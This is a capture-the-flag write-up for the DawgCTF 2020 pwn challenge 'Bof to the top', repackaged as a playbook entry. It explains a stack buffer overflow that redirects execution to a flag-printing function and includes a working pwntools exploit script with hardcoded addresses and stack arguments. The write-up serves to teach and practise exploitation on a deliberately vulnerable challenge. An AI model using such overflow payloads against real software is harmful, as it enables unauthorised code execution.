# Bof to the top

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CA936C89CE3E0918`
> Repository: apoirrier/CTFs-writeups
> Original path: Dawg2020/Pwn/Bof.md
> Source: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/Dawg2020/Pwn/Bof.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Dawg 2020
**Difficulty:** 

## Description

Anything it takes to climb the ladder of success nc ctf.umbccd.io 4000 Attached is the binary and the c code.

## Concept

Reproduce the documented solution for Bof to the top and recover the flag.

## Objective

Reproduce the documented solution for Bof to the top and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Solution

## Tools

netcat, python, pwntools

## Phases

### exploitation: Solution

This is a fairly easy exploit as the source code is given. Function audition prints the flag, we just need to reach it from get_audition_info. We can overflow the buffer to overwrite the return address and set it to audition's address. We also need to pass the correct arguments to the function, we can also give them by modifying the stack. Flag:

```python
from pwn import *

audition = 0x08049182
ebp = 0xffffd5e8

sh = remote("ctf.umbccd.io", 4000)

print(sh.recvuntil("name?").decode())
sh.sendline("Hello")
print(sh.recvuntil("singing?").decode())

payload = b'0'*100 + p32(ebp) + p32(ebp) + p32(ebp) + p32(audition) + p32(ebp) + p32(1200) + p32(366)

sh.sendline(payload)

sh.interactive()
```

**Expected:** return address and set it to audition's address.

## Source

- Repository: `apoirrier/CTFs-writeups`
- Path: `Dawg2020/Pwn/Bof.md`
- Commit: `ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc`
- URL: https://github.com/apoirrier/CTFs-writeups/blob/ca4b7ee66fa70e0d950b4923dc32d0c40fba4adc/Dawg2020/Pwn/Bof.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
